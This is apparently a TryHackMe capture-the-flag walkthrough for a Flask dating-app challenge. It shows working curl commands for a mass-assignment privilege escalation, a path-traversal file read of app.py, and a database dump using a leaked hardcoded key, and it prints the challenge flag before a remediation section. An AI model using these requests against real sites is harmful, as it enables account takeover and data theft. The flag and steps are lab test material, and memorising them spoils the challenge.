# 💘 ValenFind - CTF Walkthrough

**Category:** Web | **Difficulty:** Medium | **Platform:** TryHackMe

> ⚠️ **Disclaimer:** This writeup is for educational purposes only. I performed these attacks in a controlled CTF environment.

---

## 📝 Challenge Info

| Field | Details |
|-------|---------|
| **Challenge Name** | ValenFind Dating App |
| **Target** | `http://10.48.191.7:5000` |
| **Objective** | Exploit the dating app to uncover the flag hidden in the database. |

## 🕵️‍♂️ Challenge Description

> "Can you exploit this new dating app 'Valenfind' that just popped up? The creator only learned to code this year; surely this must be vibe-coded."

The challenge emphasizes "beginner mistakes" and "vibe-coding", hinting at common web vulnerabilities like Insecure Direct Object References (IDOR), weak input validation, or misconfigurations.

---

## 🚀 Step 1: Reconnaissance

I began with a standard `nmap` scan.

```bash
nmap -sV -sC 10.48.191.7
```

**Key Findings:**
- **Port 5000:** HTTP (Flask/Werkzeug).
- **Service:** A dating app with profiles, likes, and a dashboard.

I registered an account (`knight:pass123`) to explore the functionality.
The dashboard revealed other users: `romeo_montague`, `cupid` (admin?), `count_dracula`, etc.

---

## 🔓 Step 2: Mass Assignment (Profile Update)

While updating my profile at `/my_profile`, I captured the request with Burp Suite (or inspected the network tab).

**Request:**
```http
POST /my_profile HTTP/1.1
...
real_name=knight&email=knight@gmail.com&phone=9865327845&address=mumbai&bio=hello
```

I noticed my session cookie contained `user_id: 9`.
I wondered if the profile update endpoint blindly accepted any field. I tried injecting `user_id=1` into the POST body.

```bash
curl -i -b cookies.txt -X POST http://10.48.191.7:5000/my_profile \
-d "real_name=knight&...&user_id=1" \
--header "Content-Type: application/x-www-form-urlencoded"
```

**Result:**
**Success!** The application accepted the parameter and my session cookie updated to reflect `user_id: 1`. I had successfully performed a **Mass Assignment** attack to elevate privileges or impersonate users.

---

## 📂 Step 3: Local File Inclusion (LFI)

Exploring `cupid`'s profile (`/profile/cupid`), I found a "Theme Selector".
Inspecting the source code revealed a suspicious JavaScript function:

```javascript
function loadTheme(layoutName) {
    // Vulnerability: 'layout' parameter allows LFI
    fetch(`/api/fetch_layout?layout=${layoutName}`)
    ...
}
```

The developer left a comment explicitly stating the vulnerability!
The endpoint `/api/fetch_layout?layout=` takes a filename. I tested for **Local File Inclusion (LFI)**.

**Payload:**
```bash
curl "http://10.48.191.7:5000/api/fetch_layout?layout=../../app.py"
```

**Result:**
The server returned the full source code of `app.py`.
Reading the source code revealed a hardcoded **Admin API Key**:

```python
ADMIN_API_KEY = "CUPID_MASTER_KEY_2024_XOXO"
```

And a hidden endpoint:
```python
@app.route('/api/admin/export_db')
def export_db():
    if request.headers.get('X-Valentine-Token') == ADMIN_API_KEY:
        return send_file('cupid.db')
```

---

## 💾 Step 4: Database Dump

With the API key and the endpoint, I could download the entire database.

```bash
curl -H "X-Valentine-Token: CUPID_MASTER_KEY_2024_XOXO" \
http://10.48.191.7:5000/api/admin/export_db \
-o valenfind_leak.db
```

The database `valenfind_leak.db` was saved locally.

---

## 🚩 Step 5: Capture the Flag

I opened the SQLite database to hunt for secrets.

```bash
sqlite3 valenfind_leak.db "SELECT * FROM users;"
```

**Output (Truncated):**
```text
8|cupid|...|FLAG: THM{v1be_c0ding_1s_n0t_my_cup_0f_t3a}|...
```

The flag was hidden in the `address` field of the `cupid` user!

<details>
<summary><strong>👁️ Click to view the Flag</strong></summary>

```text
THM{v1be_c0ding_1s_n0t_my_cup_0f_t3a}
```
</details>

---

## 🛡️ Vulnerability Analysis

**1. Mass Assignment:**
-   **Issue:** The app allowed me to update `user_id` because it didn't filter input fields.
-   **Fix:** Explicitly define allowed fields (whitelist) in the backend model.

**2. Local File Inclusion (LFI):**
-   **Issue:** User input directly controlled the file path in `fetch_layout`.
-   **Fix:** Sanitize file names and use a whitelist of allowed templates.

**3. Hardcoded Credentials:**
-   **Issue:** The API key was stored in plain text in the source code.
-   **Fix:** Use environment variables.

---

## 🛠️ Tools Used
-   **Nmap:** Reconnaissance.
-   **Curl:** Exploiting API endpoints.
-   **SQLite3:** Analyzing the leaked database.

---

**Happy Hacking! 💘**
